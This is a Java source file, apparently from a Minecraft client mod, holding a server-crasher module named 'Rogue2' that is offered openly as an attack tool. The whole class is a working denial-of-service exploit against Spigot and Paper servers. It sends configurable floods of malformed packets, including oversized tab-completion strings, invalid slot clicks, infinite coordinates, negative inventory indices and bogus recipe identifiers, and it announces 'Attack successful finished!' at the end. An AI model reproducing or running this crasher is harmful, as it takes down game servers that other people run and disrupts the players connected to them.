package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.c2s.play.PickFromInventoryC2SPacket;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket;
import net.minecraft.network.packet.c2s.play.RecipeBookDataC2SPacket;
import net.minecraft.network.packet.c2s.play.RequestCommandCompletionsC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.util.Identifier;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.Arrays;
import java.util.List;

public class Rogue2 implements Crasher {
    private static final String METHOD_NAME = "Rogue2";
    private boolean enabled = false;
    private final List<String> commands = Arrays.asList(
            "msg","minecraft:msg","tell","minecraft:tell","tm","teammsg",
            "minecraft:teammsg","minecraft:w","minecraft:me");

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        boolean tabException = args[3].equals("true");
        boolean buttonException = args[4].equals("true");
        boolean illegalPos = args[5].equals("true");
        boolean spigotException = args[6].equals("true");
        boolean slotException = args[7].equals("true");
        boolean recipeException = args[8].equals("true");
        setEnabled(true);

        var screenHandler = mc.player.currentScreenHandler;
        Int2ObjectArrayMap<ItemStack> int2ObjectArrayMap = new Int2ObjectArrayMap<>();
        int2ObjectArrayMap.put(0, new ItemStack(Items.ACACIA_BOAT));
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();

        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        for (int i = 0; i < packets; i++) {
            if (tabException)
                commands.forEach(c -> PacketHelper.send(
                        new RequestCommandCompletionsC2SPacket(0, c + bypassHelper.getNBTTagString(2000))));
            if (buttonException)
                PacketHelper.send(new ClickSlotC2SPacket(
                        screenHandler.syncId, screenHandler.getRevision(),
                        36, -1, SlotActionType.SWAP,
                        screenHandler.getSlot(0).getStack().copy(), int2ObjectArrayMap));
            if (illegalPos)
                PacketHelper.send(new PlayerMoveC2SPacket.PositionAndOnGround(
                        Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY, true, false));
            if (spigotException)
                PacketHelper.send(new PickFromInventoryC2SPacket(-1));
            if (slotException)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, 127, 0, SlotActionType.PICKUP_ALL,
                        ItemStack.EMPTY, new Int2ObjectArrayMap<>()));
            if (recipeException && protocol >= 768)
                PacketHelper.send(new RecipeBookDataC2SPacket(Identifier.of(String.valueOf(Integer.MAX_VALUE))));
        }

        if (recipeException && protocol < 768)
            msgHelper.sendMessage("To use RecipeException you must be using &cVersion 1.21.3+ (Protocol: 768)&7, and your current protocol is &c" + protocol, true);

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[10], tabException[true], buttonException[false], illegalPos[false], spigotException[false], slotException[false], recipeException[false]"; }
    @Override public String getDescription() { return "Exception Crasher [spigot/paper crasher]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("TabException", OptionType.BOOLEAN),
            new OptionUtil("ButtonException", OptionType.BOOLEAN),
            new OptionUtil("IllegalPos", OptionType.BOOLEAN),
            new OptionUtil("SpigotException", OptionType.BOOLEAN),
            new OptionUtil("SlotException", OptionType.BOOLEAN),
            new OptionUtil("RecipeException", OptionType.BOOLEAN)
        );
    }
}
